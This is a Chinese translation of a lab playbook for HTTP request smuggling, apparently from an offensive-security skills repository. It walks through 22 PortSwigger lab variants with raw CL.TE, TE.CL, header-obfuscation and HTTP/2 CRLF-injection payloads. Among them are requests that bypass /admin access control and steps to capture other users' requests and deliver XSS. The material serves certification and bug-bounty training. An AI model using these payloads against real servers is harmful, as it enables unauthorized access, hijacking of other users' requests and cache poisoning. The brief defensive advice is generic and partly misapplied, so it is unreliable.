---
name: HTTP Request Smuggling — Complete Deep Dive
title: HTTP 请求走私 — 完整深入解析
description: 完整的 PortSwigger 深入解析，针对每一种实验环境变体给出精确的 Payload，包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/http-request-smuggling/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# HTTP 请求走私 — 完整深入解析

> **深入解析实验手册** — 覆盖每一种 PortSwigger 实验环境变体的精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金狩猎
- 构建漏洞利用链
- 理解各类绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：漏洞利用
- 应用标准的实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞进行串联。

## 实验环境作战手册

### 实验 1：CL.TE 基础 🟡 从业者
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0


G
```
前端使用 Content-Length，后端使用 Transfer-Encoding。`G` 会使下一个请求被污染为 `GPOST`。
---

### 实验 2：TE.CL 基础 🟡 从业者
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

5c

GPOST / HTTP/1.1

Content-Type: x

Content-Length: 15


x=1

0


```
---

### 实验 3：TE 头部混淆 🟡 从业者
```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```
或者：`Transfer-Encoding : chunked`、`Transfer-Encoding: xchunked`、`Transfer-Encoding: chunked\n`
---

### 实验 4：通过差分响应确认 CL.TE 🟡 从业者
发送两次 CL.TE 探测。第一次：正常。第二次：超时或 404 = 已确认。
---

### 实验 5：通过差分响应确认 TE.CL 🟡 从业者
相同思路 —— 第二个请求超时即可确认失步（desync）。
---

### 实验 6：绕过前端访问控制 CL.TE 🟡 从业者
```http
POST / HTTP/1.1
Content-Length: 116
Transfer-Encoding: chunked

0


GET /admin HTTP/1.1

Host: TARGET

Content-Length: 10


x=
```
走私的 `/admin` 请求绕过了前端访问控制。
---

### 实验 7：绕过前端访问控制 TE.CL 🟡 从业者
同一思路：通过 TE.CL 失步走私管理请求。
---

### 实验 8：揭露前端重写行为 🟡 从业者
走私一个指向会回显输入的参数的请求。回显的内容会显示前端添加了哪些头部。
---

### 实验 9：捕获其他用户的请求 🟡 从业者
向评论/存储端点走私一个 POST。受害者的请求会被附加为评论正文。
---

### 实验 10：投递反射型 XSS 🟡 从业者
向反射型端点走私一个在 User-Agent 中携带 XSS Payload 的请求。
---

### 实验 11：响应队列投毒 H2.TE 🟡 从业者
HTTP/2 前端、HTTP/1.1 后端。走私完整请求 → 响应队列错位。
---

### 实验 12：H2.CL 走私 🟡 从业者
HTTP/2 允许 `Content-Length` 头部。后端（HTTP/1.1）按 CL 处理 → 失步。
---

### 实验 13：HTTP/2 CRLF 注入 🟡 从业者
```http
Foo: bar\r\nTransfer-Encoding: chunked
```
HTTP/2 二进制分帧允许在头部值中出现 CRLF → 后端会看到 TE 头部。
---

### 实验 14：HTTP/2 请求拆分 CRLF 🟡 从业者
通过 HTTP/2 头部值中的 CRLF 注入一个完整的第二个请求。
---

### 实验 15：0.CL 走私 🔴 专家
后端忽略 `Content-Length: 0` 并读取正文 → 正文成为下一个请求的前缀。
---

### 实验 16：CL.0 走私 🔴 专家
后端返回 `Connection: keep-alive` 但忽略 Content-Length → 残留的正文会污染下一个请求。
---

### 实验 17：通过走私实施 Web 缓存投毒 🔴 专家
走私一个请求，用 XSS Payload 污染静态资源的缓存。
---

### 实验 18：通过走私实施 Web 缓存欺骗 🔴 专家
走私一个请求，使受害者的私有页面被缓存到某个公开 URL 之下。
---

### 实验 19：H2 请求隧道绕过访问控制 🔴 专家
通过 HTTP/2 连接隧道化走私请求，以绕过访问控制。
---

### 实验 20：通过 H2 隧道实施缓存投毒 🔴 专家
将 H2 隧道与缓存投毒相结合。
---

### 实验 21：客户端失步 🔴 专家
基于浏览器的失步：同一连接上的 CL.0 会导致浏览器错误解析响应边界。
---

### 实验 22：服务端基于暂停的失步 🔴 专家
在请求中途暂停，以在那些对不完整请求处理方式不同的服务器上触发基于超时的失步。
---


## 蓝队检测
- 监控访问日志，寻找异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建能识别通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以实现升级
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过方法说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志，寻找异常的访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 约束各组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger 实验环境](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/http-request-smuggling/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
